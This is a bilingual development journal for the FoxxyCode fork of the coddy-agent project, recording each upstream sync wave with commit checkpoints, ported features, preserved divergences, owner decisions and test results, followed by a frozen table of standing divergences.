g# Upstream sync history

This is the archived detailed journal. Keep wave narratives, validation logs, live-run evidence and superseded follow-ups here; `UPSTREAM_SYNC.md` holds only the current synchronization state and the standing registry. The archived text is kept as it was written, including instructions and checkpoints that were current at the time, apart from relative links repaired for this file's own location and one wording correction.

---

## Coddy 1.3.23–1.3.30 on PR #198

The source baseline is the head of #198 (`9f8e24ebe`, through `d20b67354531`).
The port in `9176086f7` integrates the final tree of `5ced4ddcffd0`. The
84 decisions include the intermediate operator-command implementation
superseded by `46653789e`. The released behavior uses forced permission
prompts. The documentation job has a 15-minute limit in `a8953341a`, while
the fork keeps its 45-minute Docker budget and its translation review process.

All four direct imports move together. For the next release, preview
`python scripts/upstream.py sync-sources --from 1.3.30 --to <next> --with-imports`
and add `--write` to apply the dependency and clean source updates. Review
conflicts, local extensions and out-of-scope files separately. The package
audit, module verification, UI suite, prompt-cache tests, lint, vet and
documentation checks passed on Windows. The full checkpoint remains at 1.3.2
pending verification and closure of the preceding waves.

Отслеживает, до какого коммита `upstream/main` (coddy-agent) мы портировали изменения
в этот форк (foxxyCode). Форк полностью ребрендирован, поэтому `git merge upstream/main`
не применяется — коммиты портируются вручную с заменой токенов `coddy → foxxycode`.

- **upstream:** `https://github.com/coddy-project/coddy-agent` (remote `upstream`)
- **Порядок обновления:** `git fetch upstream --prune`, затем сравнить
  `git log --oneline <last-synced>..upstream/main` и портировать непортированное.

---

## Sync through upstream 1.2.89 — 2026-12-04

Checkpoint: `8fd087c88f2c7c645a4db5b291dc42afb3cb08e7` (tag `1.2.89`), following `1a295ccd2629da0f1bfa40ca8082a9171695d34c` (`1.2.88`). Implementation: `70bc3956f48d9f00de940e2dc4fd6b99a49831b6`, with translations and synchronization records in `c6b12f92b7dc99131dadc6e367031d64b492802b`, on branch `codex/upstream-1-2-89`, rebased onto the PR #179 merge `e4bd1499f6021d98e67978d08ddab64616b95640`. All ten commits are accounted for: eight constituent changes (six adapted, two reviewed with nothing to carry) and two redundant integration merges. No remaining work in this range.

- Ported the Russian documentation tree, navigation, schema descriptions, source stamps, translation checks and bilingual generated hubs/llms documents. Added Russian stemming, language-specific libraries, positional cross-language anchors and language selection through `metadata.lang`, `FOXXYCODE_LANG`, locale detection and `lang=` across the CLI, console, HTTP, remote, ACP, messenger and agent tools.
- Carried the same range's web reader, Markdown/KaTeX, Telegram polling, completion and man-page changes. The fork's existing newer dependency and toolchain versions were retained rather than taking the upstream updates. The Russian tree covers the fork-only pages and the final PR #179 state on `main`.
- Preserved FoxxyCode branding, GitHub Pages, `/foxxycode/*`, `X-FoxxyCode-*`, `foxxycode_docs_*`, existing prompt/task plumbing, registered divergences and the Chromium 104 baseline. The upstream-only site generator and Russian changelog were not added: this fork uses `-publish` and has no English changelog source.
- Validation: focused Go suites, full `make test` (the full-tag Go tree plus 397 SPA files / 4,210 tests), `make lint`, `make docs-check`, `make site-check`, agent-rule adapters, fork registry, branding, ledger and state checks pass. The real CLI, HTTP API and web reader render and search Russian pages and resolve English section anchors. The Russian reader capture is on the origin `screenshots` branch. Scope and adaptations: `docs/plans/upstream-1.2.89-port.md`.

## Sync through upstream 1.2.88 — 2026-11-29

Checkpoint: `1a295ccd2629da0f1bfa40ca8082a9171695d34c` (tag `1.2.88`), following `f573a2bbb5ee15fa4f06361aa8232b500c2c289e` (`1.2.85`). Implementation: `599bf95ce8c42d52b570a57c4371874591525f0a` on branch `codex/upstream-1-2-88`, based on PR #174 head `40e308487ae806001089befd4398c0c8110750b9`. All 21 commits are accounted for: 18 adapted constituent changes and three redundant integration merges. No remaining work in this range.

- Ported native multi-arch image builds: both build stages run on the build platform and cross-compile, so no step runs under emulation; the `TARGETOS`/`TARGETARCH` defaults that made the `linux/arm64` variant ship an x86-64 binary are gone, and `scripts/check-image.sh` (`make check-image`, a pull-request job and a release gate before the push) reads each variant's ELF header.
- Ported the composer that grows with its draft and expands under the chat header, transcript selections offered as quotes, pickers kept inside an expanded field, another session opening at its newest message, and the start screen's permission chip following the live configured mode through `permissionMode` on `GET /foxxycode/info`.
- Ported unsaved-settings awareness: Save stands out, closing over edits asks first, edits made during a save survive, and a page switched to another environment refuses the save with a reason instead of writing elsewhere.
- Preserved every registered divergence, the `browser` build tag, localized dictionaries, visual-viewport bounds, queue de-duplication and the workspace recovery path. Chromium 104 has no `:has()`, so the new states are React marker classes; dynamic viewport rules keep `vh` fallbacks and the save animation stops for both reduced-motion preferences and the fork's reduced-effects host setting.
- Validation: the focused Docker, HTTP and SPA suites pass, including the permission-mode reload and OpenAPI contract tests (12 permission-chip cases, 15 unsaved-settings cases) and the complete SPA suite at 397 files / 3,998 tests after the merge with current main. `make lint`, `make check-windows`, `make lint-windows`, `make docs-check`, `make site-schema-check` and the 94 upstream-helper tests pass. Real-Chromium checks cover long prompts, quotes, unsaved settings and the long-transcript scenario at desktop and phone sizes. The real Docker image build did not run on the Windows host, which has no Docker; the Dockerfile/platform BDD tests and the new CI job cover it. Scope and adaptations: `docs/plans/upstream-1.2.88-port.md`.

## Sync through upstream 1.2.85 — 2026-11-27

Checkpoint: `f573a2bbb5ee15fa4f06361aa8232b500c2c289e` (tag `1.2.85`), following `22f03f281f34b30f8713701d4c2a620e505d78cb` (`1.2.83`). Implementation: `8316e10ed8d244f4c2c49820a08c84a376e975fd` on branch `codex/upstream-1-2-85`, based on current `main` `b6665daf3caaf7c63f5069bd298458872b1045cf`. All 34 commits are accounted for: 27 adapted constituent changes and seven redundant integration/release merges. No remaining work in this range.

- Ported the session goal, evidence-based supervisor, bounded continuations and recovery, read-only verifier and watchdog across the console, remote console, web UI, ACP, HTTP, Telegram and Pachca; `/compact` model/reasoning options and picker; skill installation without system git or a system temp directory; the late-folder Files fix, fitted branch names and the Windows Resume/code-scanning fixes.
- Preserved every registered divergence, both compaction engines, SVN and editor integrations, localization, session persistence and the Chromium 104 baseline. The existing larger app.js budget and newer KaTeX/Commander versions are retained.
- Adapted standalone `foxxycode http` to install the same verifier as the other surfaces; the live scenario ends with `verified: true`. The Windows loop test uses unique atomic tool-call IDs. Goal badges avoid runtime-dependent color-mix evaluation, and the phone sheet has a `vh` fallback before `dvh`. The marketplace fixture uses valid Windows file URLs, and go-git's drive-host form is normalized by the built-in loader.
- Validation: the final sequential `make test`, `make check-windows` and `make lint-windows` gate passes on native Windows, including all full-tag Go packages and 387 SPA files / 3,874 tests; `make lint` passes on the resulting tree. Focused Go/HTTP/console suites, fork guards, documentation/schema checks, embedded builds, Chromium 104 and the agent-rule adapters also pass. The real standalone UI and the WSL console scenario produced all six documentation captures from FoxxyCode. Scope and adaptations: `docs/plans/upstream-1.2.85-port.md`.

## Sync through upstream 1.2.83 — 2026-11-26

Checkpoint: `22f03f281f34b30f8713701d4c2a620e505d78cb` (tag `1.2.83`), following `cd42d7df06fb3c64c1b482e7c4463f3fc239ebb4` (`1.2.79`). Implementation: branch `codex/upstream-1.2.83`, based on current `origin/main` `5bc8593ba`. All 11 commits are accounted for: seven adapted constituent changes and four redundant integration/release merges. No remaining work in this range.

- Ported composer caret alignment at fractional zoom and screen densities with a real-engine check; named instruction-file prompt blocks and unreadable-file diagnostics; remote fetching before the branch menu with remote-only tracking picks and cached failure warnings; and tgfake `v1.0.0` as an external Go module/tool with a pinned CI release stand.
- Preserved every registered divergence, SVN workspace controls, deleted-worktree recovery, localization, the staged-file Prettier policy and the Chromium 104 baseline. Upstream's whole-SPA formatting sweep is not applied; touched files are formatted individually. The three branch-menu captures come from the real FoxxyCode component, not Coddy-branded media.
- Validation: full shipped-tag `make test` with 3,798 SPA tests and the complete Go tree, `make lint`, `make check-windows`, `make lint-windows`, `make docs-check`, schema/fork guards and agent-rule adapters pass. Embedded SPA/full-tag documentation builds and Chromium 104 checks pass. The real-Chromium caret matrix passes all zoom, density and scrolling cases with zero differing pixels. The new Git fetch process also passes the desktop console-window guard. Scope and adaptations: `docs/plans/upstream-1.2.83-port.md`.

## Sync through upstream 1.2.79 — 2026-11-25

Checkpoint: `cd42d7df06fb3c64c1b482e7c4463f3fc239ebb4` (tag `1.2.79`), following `d81d6cca0c12716035a0539130cab8ac66fe2a27` (`1.2.73`). Implementation: `7cdd8efa3b01994db27b9cb39d1504e8a74542a5`, based on PR #167 head `4959cccf21767fe95c7f08dc50c20f153b3f460e`. All 43 commits are accounted for: 29 adapted constituent changes and 14 redundant integration/release merges. No remaining work in this range.

- Ported strict loopback-origin CORS for agents and relays, localized recovery guidance and dry-run warnings; non-streaming and cached token usage; complete Anthropic cache accounting; phone-safe History filters; accessible portalled shared-file menus; Codex keep-alive and headerless-stream handling; uppercase-first proxy resolution; Vite/Vitest updates; and govulncheck in the AppSec gate.
- Preserved every registered divergence, including chunk-level idle guards, complete tool calls after truncation, transport/debug/system-proxy behavior and cumulative turn usage. Retained POST reveal and independent action errors, localized UI, SVN and the Chromium 104 baseline. Existing newer Go and x/crypto security versions were not downgraded.
- Validation: full shipped-tag `make test` with 3,776 SPA tests and the complete Go tree, `make lint`, full `make docs-check`, schema/fork/rebranding guards, both editor changelog suites and 185 VS Code tests pass. Embedded SPA/Chromium 104, layout, the full phone overflow grid and the real-engine artifact-card matrix pass. Three documentation captures come from real FoxxyCode components on an isolated stand. Scope and adaptations: `docs/plans/upstream-1.2.79-port.md`.

## Sync through upstream 1.2.73 — 2026-11-20

The checkpoint `d81d6cca0c12716035a0539130cab8ac66fe2a27` follows `b9f75122ff13706b8716b162b88a2bfb36a6203b`. The port is in `2823fa12839a85ac46deb3e3120ad01d83135464` and `227df070b478932160436bdd6c59902f3cccb66f`. The ledger covers 15 adapted commits and one redundant integration merge.

- Ported the workspace Files window, Git Edits, the revised chat views and composer, workspace preferences, conditional and range requests, signed media across Swarm, and the built-in Git backend.
- Preserved FoxxyCode output and authentication contracts, the SVN workspace controls, and the Chromium 104 baseline. Git and Subversion working copy counts open the Coddy Edits window by default. Appearance can enable the changed-files card below the transcript.
- Connected Edits to IntelliJ and VS Code through the existing IDE event stream. Text changes can be reviewed block by block in the source editor. Accept keeps the block and clears its review marker. Reject restores that block through the editor's normal undoable edit flow. The full native comparison is available for context and for changes that cannot be reviewed in the source editor.
- The [web UI guide](../surfaces/web-ui.md#chat-layout) includes captures from the running offline stand. The workspace, changes and IDE routes are documented in the [HTTP reference](../reference/http-api.md#workspace-files-and-edits).

- Port checks covered the embedded build, Chromium 104, the SPA and VS Code suites, focused HTTP and Swarm scenarios, and the live browser stand. Follow-up checks covered the Windows x64 IntelliJ package, both hover states in light and dark editors on JetBrains Platform 233, Accept, Reject, and native Undo.

## Sync through upstream 1.2.72 — 2026-11-19

Checkpoint: `b9f75122ff13706b8716b162b88a2bfb36a6203b` (commit of annotated tag `1.2.72`), following `706eeeecf6d9e4f17f1f509acc7f7a3e89d28d25` (`1.2.70`). Implementation: `ad5eae0d3d85038c56a3eba0e84db9e7c008cc4b`, based on current `origin/main` `3e5b721c5ea71b8c732fa7c9d87b7251185c5dc1`. All eight commits are accounted for: seven adapted changes and one redundant integration merge. No remaining work in this range.

- Ported visible message-edit state with draft and attachment recovery, plus undo of the last sent edit. Rewind keeps the cut messages, UI log and tool-call detail in a bundle-local snapshot; the new undo endpoint cancels the edited turn and restores the conversation without reverting workspace files. Swarm session deduplication now uses the topology's deterministic hop-by-hop tie-break, with the upstream ring, lease and warning tests included.
- Preserved every registered fork divergence, including cross-process session refresh for both rewind and undo, queue and stop-notice behavior, paged transcripts, scheduler and child-session read-only rules, localization and the Chromium 104 baseline. The HTTP handler, OpenAPI, narrative guides, DESIGN and both editor changelog twins stay in step.
- Validation: full shipped-tag `make test` with 3,499 SPA tests and the complete Go tree, focused backend and SPA tests, fork guards, rebranding, documentation checks, both editor changelog suites, embedded build and `make lint` pass. Layout, the full phone overflow grid and the complete 3,306-message transcript-window/two-browser/swarm scenario pass. Two documentation captures come from the real FoxxyCode offline stand, which also verified Undo end to end. Scope and adaptations: `docs/plans/upstream-1.2.72-port.md`.

## Sync through upstream 1.2.70 — 2026-11-14

Checkpoint: `706eeeecf6d9e4f17f1f509acc7f7a3e89d28d25` (commit of annotated tag `1.2.70`), following `30fccb74140d42cc9b6a9e234d5eb831404fd3c5` (`1.2.60`). Implementation: `0b1a17bcb65f8b1e3772de483f06e3d59e4ca1d7`, based on PR #162 head `7173b71a434ee42b133f4b88a6efd2b2582b0048` with its review follow-ups. All 38 commits are accounted for: 36 adapted changes and two redundant integration merges. No remaining work in this range.

- Ported Mermaid/SVG diagrams and KaTeX formulas with lazy content-hashed renderer chunks, project scheduler jobs with fixed roots and digest-bound trust, configurable character-capped memory notes, pinned-row dragging, correctly timed UI-log notices, the Memory settings regrouping, swarm file-transfer coverage and the contributor-rule updates. The queued-message alignment change and its revert cancel out.
- Preserved every registered fork divergence, legacy `sched_` run history, `docs`/`debug` job modes, retry and continuation budgets, queue and stop-notice behavior, cross-process state, both compaction engines, Summary, IDE context, SVN, exports, localization and the Chromium 104 baseline. `ui.Handler()` serves the committed 137 renderer chunks immutable; `app.js` keeps the fork's 2.65 MB baseline budget and renderer-marker guard.
- Validation: full shipped-tag `make test` with 3,452 SPA tests, `make lint`, `make check-windows`, `make lint-windows`, agent-rule adapters, focused backend and UI tests, all seven themes of `check:diagrams`, fork guards, documentation/schema checks and both editor changelog suites pass. Eleven screenshots come from the real FoxxyCode stand, not Coddy-branded media. Scope and adaptations: `docs/plans/upstream-1.2.70-port.md`.

## Sync through upstream 1.2.60 — 2026-11-12

Checkpoint: `30fccb74140d42cc9b6a9e234d5eb831404fd3c5` (commit of annotated tag `1.2.60`), following `1e1cd320a1a0408d4a52155c8d76e31d4550e83e` (`1.2.56`). Implementation: `18d49d6fcf1fa57740d91694f680108d9f2fe359`. All 58 commits are accounted for: 52 adapted changes and six redundant integration merges. No remaining work in this range.

- Ported the Telegram Mini App with signed admin launch, responsive Telegram navigation, the Pachca integration bot, quoted replies and admin-restricted messenger turns, explicit `allow_reasoning_off`, vendor-neutral rule adapters with transactional delivery, and the rpa-gen-rules 1.3.4 updates. The no-op `.codex/rules.md` index is removed.
- Preserved every registered fork divergence, retry and continuation budgets, queue and stop-notice behavior, cross-process state, both compaction engines, Summary, provider templates, IDE context, SVN, exports, localization, GitHub Pages publication and the Chromium 104 baseline. The Kimi Code adapter receives the same YAML-list and lifecycle support and joins `make test-agent-rules`.
- Validation: focused and full-tag Go compilation/tests, UI type checking and localization, all adapter contracts, fork guards, documentation/schema checks, Chromium 104 build, and the real `check:telegram` scenario pass. Three new screenshots come from the real FoxxyCode/tgfake stand, not upstream media. Scope and adaptations: `docs/plans/upstream-1.2.60-port.md`.

## Sync through upstream 1.2.56 — 2026-11-06

Checkpoint: `1e1cd320a1a0408d4a52155c8d76e31d4550e83e` (tag `1.2.56`), following `cc012f2b890a5a271b40dd15566a43b922669ce3` (`1.2.54`). Implementation: `970f493d88063526f9297081d02a4e3ab0ae473a`; Windows backup follow-up: `d80c6de963f641619bdc30dd78e5e8409014e03a`. All 16 commits are accounted for: 14 adapted changes and two redundant integration merges. No remaining work in this range.

- Ported workspace-scoped skill/subagent catalogs and new-chat completions, project skill deletion, the responsive folder browser, desktop History/Tasks behavior, additive standard directories, JSON-only MCP/marketplace declarations with backed-up migration, digest-bound project marketplace trust, MCP secret redaction, mandatory instruction layers and loop defaults. Semgrep SARIF excludes inline-suppressed findings.
- Owner decisions: take defaults 165/2/1, all migration and Settings changes, four always-read skill/subagent folders, marketplace trust and mandatory documents. `.claude/agents` is loaded only through explicit `subagents.dirs`.
- Preserved every registered fork divergence, retry limit 10, continuation budgets, cycle/quarantine behavior, prompt variants and IDE context, asynchronous MCP trust, TLS overrides, shared encoding, cross-process session state, both compaction engines, Summary, SVN, exports and localization. Migration preserves original UTF-16 backup bytes and checks for an intervening config save. Scope and evidence: `docs/plans/upstream-1.2.56-port.md`.
- History retains persisted filters/status, grouping, pinned rows, tags, project scope, counts, pagination, activity/error state and IDE session restoration. Desktop selection/backdrop leaves Tasks open; the stacked shell retains its closing behavior. The port does not replace the session persistence format.
- Validation: Linux shipped-tag `make test` without cached results (3,314 SPA tests and native Chromium), full Linux non-UI `make test-race` on Go 1.26.10, the final migration guard's package race run, prompt-cache, fork guards, lint/type checking, documentation, schema and plugin changelog checks. Native Windows Go UI/browser tests, Chromium layout, overflow, chevrons, History/Tasks and Settings checks and Chromium/WebKit folder scrolling pass; documentation embeds real captures. A concurrent Windows full run exceeded session-list and MCP timing budgets; all affected tests pass ten isolated repetitions with their original limits. See the scope record for platform details. CI's tag matrix and publication are outside this local task.

## Sync through upstream 1.2.54 — 2026-11-01

Checkpoint: `cc012f2b890a5a271b40dd15566a43b922669ce3` (tag `1.2.54`), following `bd28a329b9bbc53874556403bb2fd00f3f01c483` (`1.2.45`). Implementation: `bec3e5a72da91a0c6c6206edea27484f946c675a`. All 40 commits are accounted for: 31 adapted records (including three merge-specific resolutions), seven redundant integration merges and the reverted model-check document pair. No remaining work in this range.

- Ported disconnected-client permission/question waits, contiguous tool-call pairing and permission-resume closure, provider proxy authentication, Anthropic history projection, History state dots and counts, workspace-local MCP management and activation, deleted-worktree recovery, shared-file cards and previews, subagent/Tasks controls, folder/branch filters and fenced-code input, and Crossreview 2.0.
- Owner decisions: follow upstream roster priority and approved custom reviewer commands, warm MCP on chat activation through the fork's asynchronous trust gate, recover removed managed worktrees, retain the 25 MiB file / 100 MiB session / no-child-sharing limits, and preserve the centered empty-chat composer and footer.
- Preserved every registered divergence, both compaction engines and Summary, retry/continuation budgets, cross-process state, shared encoding, export formats, SVN, localization, send shortcuts and Chromium 104. The fork's export projection strips UI-only file placement tags while keeping Markdown indentation, user-authored text and the saved chat intact. Scope: `docs/plans/upstream-1.2.54-port.md`.
- Validation passed: complete shipped-tag `make test` (3,245 SPA tests), full non-UI `make test-race` with no races, host/Windows lint, Windows cross-build/vet, prompt-cache, fork guards, focused export race scenarios, schema synchronization, documentation checks and Crossreview vendor reproducibility. Real Chromium layout/overflow/chevron and Chromium/WebKit folder scrolling passed. The 3,306-message transcript harness passed direct, two-browser and swarm cases with CPU throttling four and budget scale two.
- Evidence is published in the `screenshots` branch under `upstream-1.2.54/round-1/` and `round-2/` (commits `03fe31d8` and `c8bf2c64`); documentation references its own lean set of real captures. Native Windows execution and graphical file-manager integration remain platform/CI coverage; the local Linux stand is headless.

## Sync through upstream 1.2.45 — 2026-10-29

Checkpoint: `bd28a329b9bbc53874556403bb2fd00f3f01c483` (tag `1.2.45`), following `419c6930450a0e3107021ad7ad0b858542d0245b` (`1.2.35`). Implementation: `eee87dce32159afe3d7ce906ced3e04c7e4df74a`. All 77 commits are accounted for in `ports.yaml`: 70 adapted records and seven redundant integration merges.

- Ported JSON-frame truncation recovery, shared MCP connections and process cleanup, worktree creation and command cwd, provider-anchored context accounting and manual/automatic compaction controls, authenticated remotes, environment isolation, relay configuration and graph navigation, settings feedback, server information, crossreview and the complete AppSec package.
- Owner decisions: port the entire range, upstream trusted `spawns` depth exception, the complete AppSec CI/scanners, remote tokens exposed through browser configuration, and the full GitHub/API docs/version footer. Worktree refresh, eager global MCP startup and the 300-second idle default follow upstream after the continuation instruction.
- Preserved every standing fork divergence, asynchronous trust-gated MCP startup, both compaction engines, Summary, shared encoding, export formats, SVN, localization, send shortcuts and Chromium 104. Scope and adaptations are in `docs/plans/upstream-1.2.45-port.md`.
- Validation passed: complete `make test` on Windows (all shipped-tag Go packages and 3,168 UI tests), lint, Windows checks/lint, prompt-cache and fork guards, documentation generation, schema synchronization and real Chromium/WebKit layout checks. Linux race verification on CI's Go 1.25 passed all packages except agent/session, which failed filesystem I/O when host C: filled. No data race was reported. Task-owned caches were removed, recovering about 5.6 GiB; WSL still could not launch, so the full race verdict is left to PR CI. Go 1.27 diagnostic incompatibilities remain outside the verified toolchain.
- Docker-backed security scanning passed the upstream gate: zero critical findings; Trivy reports three high and 13 medium dependency findings, and Semgrep reports 42 warnings. Report-only findings remain visible; the severity policy is unchanged.
- Built the Windows x64 IntelliJ development ZIP `0.0.0-dev-upstream-1.2.45`; all 112 Kotlin unit tests pass through JUnit. Gradle's worker argfile cannot resolve this machine's Cyrillic paths, so the same compiled tests run with a manifest classpath. Additional before/after, light and narrow evidence is on the `screenshots` branch under `upstream-1.2.45/` (commit `ef281ee6b1348fa94569db577970b556066b0140`). Acceptance checks are in `docs/plans/upstream-1.2.45-test-plan.md`.

## Sync through upstream 1.2.35 — 2026-10-26

Checkpoint: `419c6930450a0e3107021ad7ad0b858542d0245b` (tag `1.2.35`), following `24bf9b367767bb0a76193c4dac57ab03b0203365` (`1.2.27`). The range contains 66 commits. Implementation: `2710b9ea32549cb1ccd8279079434955916548a0`; `ports.yaml` records 60 adapted commits and six redundant integration merges.

- Ported concurrent MCP startup/progress and one initialization-timeout retry, finished-subagent resume, HTTP default headers, Android/Termux builds and tmux recommendations, archive/marketplace plugin installation, read-image transport/UI/Telegram/export and Codex catalog/context-window fixes.
- Owner decisions: preserve asynchronous MCP on every surface; separate background continuation budget 5 with 5/20/80/120/120-second pauses; no max_turns spending, ordinary memory budget and shared llm_continue switch. Recapture changed surfaces only.
- Preserved trust gates, shared text encoding, browser screenshots, localization, command pagination, both compaction engines and the fork's document export engine. Fixed obsolete MCP declaration publication and retained export attachments after moving a session bundle.
- Validation: full Go tag suite; all 2,976 SPA tests; make lint, lint-windows, check-windows, test-cache and docs-check; real Chromium layout/menu/overflow and WebKit scroll checks. The late integration tests cover the background budgets and superseded MCP declarations. MCP binary/npx/HTTP/SSE end-to-end calls passed with npm on PATH.
- Android NDK builds and the race detector require a C toolchain unavailable locally. CI retains those jobs. Scope, intentional media omissions and validation are recorded in `docs/plans/upstream-1.2.35-port.md`.

## Sync through upstream 1.2.27 — 2026-10-20

Checkpoint: `24bf9b367767bb0a76193c4dac57ab03b0203365` (commit of annotated tag `1.2.27`, tag object `b871635452e2a9e37d00dcda960c889ae045a2c7`), following `a9ed5bbc88916fb7b95f27fa9558104c7ddee1f5` (`1.2.18`). The range contains 45 commits, consolidated as a net-change port.

- Ported skill-history documentation, one-folder rules discovery and stable prompt generations, both message queue modes with attachments, MCP management across the web, console and Telegram, session settings retention, config revision checks and minimal saves, settings caching and save feedback, and Escape dismissal of rail screens.
- The owner approved the first populated project rules root, stable standing rules with scoped rules delivered once in the activating message or tool result, both `steer` and `after_turn` queue modes, the first-use preference question, and the upstream contributor workflow updates.
- Preserved FoxxyCode's configured send shortcut. Tab chooses the alternate queue mode only outside suggestion menus. Preserved the legacy `.foxxyrules` / `.foxyrules` fallback roots, paginated slash catalog, localization, project trust, provider prompts, both compaction engines, retry and continuation budgets, cross-process history refresh, stop notices, and the Chromium 104 baseline.
- Preserved asynchronous MCP bootstrap and workspace switching. Publication is bound to its connection generation, so a late dial cannot install clients into a newer workspace or a closed session. Restored sessions defer their initial MCP connection until the first turn. Project switches are stored in the agent home, outside the checkout, and shared state files use process-wide file locks.
- Browser verification found and fixed queued-image extraction for Windows drive and UNC paths. A regression covers both forms; the relay browser run verifies authenticated thumbnails and originals, live delivery, draft recovery, ordering, stop behavior and two-client synchronization.
- Implementation commit: `07fe9d3ce37acd0a7be6dcb77d3fe1c7f43fbc71`. All 45 commits are accounted for in `ports.yaml`: 41 adapted constituent/PR-merge records reference that bundle, and four overlapping integration merges are skipped as redundant. A scan of the complete range reports no pending commits.
- Validation: UI tests passed 310 files / 2920 tests; `make lint`, `make check-windows`, `make lint-windows`, `make docs`, `make docs-check`, `make site-schema-check`, typechecking and the embedded build passed. All 27 requested behavioral guard tests executed and passed, as did registry integrity. Real pty runs cover queue modes and MCP controls; Chromium layout, phone overflow and chevron checks and WebKit folder-dialog checks passed. Screenshots are embedded in the corresponding feature pages; additional before/after and light/narrow evidence is on the `screenshots` branch under `upstream-1.2.27/`.
- Final regression: `GOFLAGS='-count=1 -timeout=20m' make test` passed on native Windows, including every tagged Go package and the 310-file UI suite. The UI BDD package took 639 seconds, exceeding Go's default ten-minute package limit. Linux race testing passed every package after rerunning the session package with corrected test synchronization and setup deadlines (117 seconds). A test sender now protects concurrent title/tool updates; lifecycle tests wait for the deletion mark and allow instrumented subprocess startup before testing a recovery deadline. Native Windows repeats cover those timing cases.

## Sync through upstream 1.2.18 — 2026-10-16

Checkpoint: `a9ed5bbc88916fb7b95f27fa9558104c7ddee1f5` (tag `1.2.18`), following `5ed775c47789a5c9ec49cfb66c0d575730599cf8` (`1.2.10`).

- Ported the net changes of #350, #353, #355, #356, #352, #369, #372 and #371.
- Provider settings fetch unsaved rows, expose catalog context windows and retain FoxxyCode's advisory vision flag. OAuth profiles isolate CLI fallback; autocomplete follows the same profile decision.
- Added structured tool cards, semantic settings groups and field hints, provider/model deep links, the 599px phone tier, archive feedback and bounded transcript pagination/rendering.
- The owner approved default completion wakes for commands and subagents, user-requested changes to the agent's own model/reasoning/compaction model, and autonomous child-model selection. Explicit `notify_on_finish: false` still disables a wake.
- The owner approved the full opt-in systemd user service, including packaged units. Installation does not enable a system-wide service.
- The catalog exposes `default` per model row. New web chats retain the valid model cookie, otherwise the alphabetically first configured model.
- Preserved SVN/browser/IDE features, provider import/export, configurable send shortcuts, config-backed localization, project trust approvals, file downloads, encoding, retry/continuation budgets, disk refresh, stop notices and the Chromium 104 baseline.
- Validation: the full tagged Go regression passed every package except one UI BDD binding whose anchored Vitest name omitted its describe group; that binding was corrected and `TestWebUISmallFixesFeature` passed on rerun. The final standalone UI suite passed 299 files / 2806 tests. `make lint`, typechecking, docsgen, the embedded build and Chromium 104 compatibility checks passed.
- Browser verification covered long transcript paging/anchoring in Chromium and WebKit, phone overflow across the grid, chevron alignment, and folder-dialog scrolling in both engines. The latter exposed WebKit scroll chaining; the modal now locks document scrolling while open and restores it on close. Screenshots of the affected surfaces accompany the documentation; additional light/narrow and before/after evidence is on the `screenshots` branch under `upstream-1.2.18/`.
- Rules review on 2026-10-18: the onboarding models probe now applies the same CLI-login assignment as the configured-provider catalog; a regression test reproduces a secondary Codex row inheriting the wrong account. The Codex hook configuration gains a Windows Python command override; direct SessionStart and PreToolUse probes confirm always-on and scoped rule delivery. The hook definition must be reviewed again through `/hooks` after this change.
- Implementation commit: `e80acc45e6512fa6e28b96ea51ec15962e20d9e1` on `codex/upstream-1.2.18`; all 67 upstream records in `ports.yaml` reference this consolidated port. Local race detection requires an unavailable CGo compiler; the PR CI runs that check on Linux.

## Sync through upstream 1.2.10 — 2026-10-14

Checkpoint: `5ed775c47789a5c9ec49cfb66c0d575730599cf8` (tag `1.2.10`), following `75c31bcc0b726a46386b0977fee997353f62a9a1` (`1.2.1`).

- Ported #332, #341, #343, #344, #345, #346, #349, the remaining #351 changes, and #354.
- Config saves omit unset fields; model selection is remembered per surface and otherwise alphabetical. `agent.model` is optional.
- Workspace changes reload configured MCP clients through the existing asynchronous readiness and trust gates, plus workspace catalogs.
- Message edits rewind the same session and never roll workspace files back. Archived chats retain their archived state when opened.
- The owner approved unlimited steps when `agent.max_turns` is omitted or zero, and removal of `agent.max_tokens_per_turn`. The `max-turns-default` and `deferred-351` registry entries are retired.
- Provider HTTP status propagation, Devin usage and UTF-8 fixes, binary-read refusal and failed-send draft/attachment recovery are included. Existing retry, continuation, encoding and transcript stop-notice policies remain.
- FoxxyCode PRs #127, #128 and #132 are explicitly excluded from this wave.

## Реестр постоянных расхождений

Решения владельца, где форк сознательно оставляет своё поведение вместо upstream. Английский
оригинал с колонками «места в коде» и «тесты-стражи» — правило
`.claude/rules/upstream-divergences.md` (его зеркало — `.cursor/rules/upstream-divergences.mdc`):
оно подгружается агенту, как только тот трогает помеченные файлы. В коде каждое место отмечено
`// fork(<id>)`, и при конфликте diff3 видно, что сторона форка выбрана намеренно.
`internal/forkguard` падает, если метка пропала, тест-страж исчез или ID здесь и в правиле
разошлись.

Перед портом волны: `git grep -n 'fork(' -- <файл>` на каждый файл, который трогает upstream,
и колонка «При следующем изменении upstream» ниже. Новое решение — строка в живом реестре
(`UPSTREAM_SYNC.md`) и в правиле, метки и тест-страж в том же PR.

Нижеследующая таблица — замороженная копия реестра на момент разделения файла (2026-11-29).
Живой реестр с актуальными строками ведётся в `UPSTREAM_SYNC.md` (и в правиле); новые решения
добавляются туда, и эта копия за ними не следит.

| ID | Upstream | Форк | При следующем изменении upstream |
|----|----------|------|----------------------------------|
| `queue-output-limit` | 1.2.27 starts queued follow-ups only after end_turn | After max_tokens, deliver unread steer in order before after_turn; keep errors and Stop waiting | Preserve the owner-selected output-cap exception, steering priority and queue bounds |
| `retry-max-default` | 1.2.0 (#329): 3 shared extra attempts | Owner-selected default of 10; about 55m30s for a wholly silent model with the default guards and delays | Preserve the shared default and explicit 0 disabling retries |
| `stall-guard-layer` | 1.1.47: `stallGuardTransport` в `transport.go` режет SSE-тело без байтов, внутри ретрай-обёртки | Guard оборачивает провайдер и считает чанки (включая `Progress`), не keep-alive; стоит снаружи ретраев | 1.1.52: режимы портированы без `stallGuardTransport`/`idleBody`; при следующих изменениях сохранять слой guard |
| `transport-debug-wrap` | 1.1.47: общий транспорт на настройку прокси из `http.DefaultTransport`, пинги HTTP/2 через x/net | Тот же общий пул, но из форковых прокси-хелперов (таймаут заголовков, системный прокси #124, пинги `http.HTTP2Config` из #125) и за debug-обёрткой | 1.1.52: режимы портированы в `buildLLMTransport` с системным прокси, debug-обёрткой, ключом пула и форковым обходом NO_PROXY/loopback; при следующих изменениях сохранять их |
